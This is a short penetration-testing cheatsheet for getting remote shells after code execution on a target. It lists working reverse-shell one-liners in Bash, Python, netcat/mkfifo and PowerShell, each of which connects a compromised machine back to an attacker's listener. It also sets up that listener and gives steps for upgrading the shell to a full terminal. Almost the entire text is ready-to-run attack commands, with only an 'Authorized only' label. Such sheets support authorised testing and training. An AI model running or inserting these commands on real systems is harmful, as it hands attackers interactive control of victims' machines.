# Cheatsheet — Reverse Shells & TTY Upgrade. Authorized only.
```bash
export LHOST=10.10.14.5 ; export LPORT=4444
nc -lvnp $LPORT         # start your listener first
```
## One-liners (run ON the target via your RCE)
**Bash**
```bash
bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1
```
**Python**
```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("'$LHOST'",'$LPORT'));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```
**nc / mkfifo**
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $LHOST $LPORT >/tmp/f
```
**PowerShell (Windows)**
```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('LHOST',LPORT);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
```
> Tip: generate any of these with the revshells.com reference, or `msfvenom` (see exploitation sheet).
## Upgrade a dumb shell to a full TTY
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# then: Ctrl-Z
stty raw -echo; fg
export TERM=xterm ; stty rows 38 cols 116
```
**Next:** `hopeup sheet file-transfer`
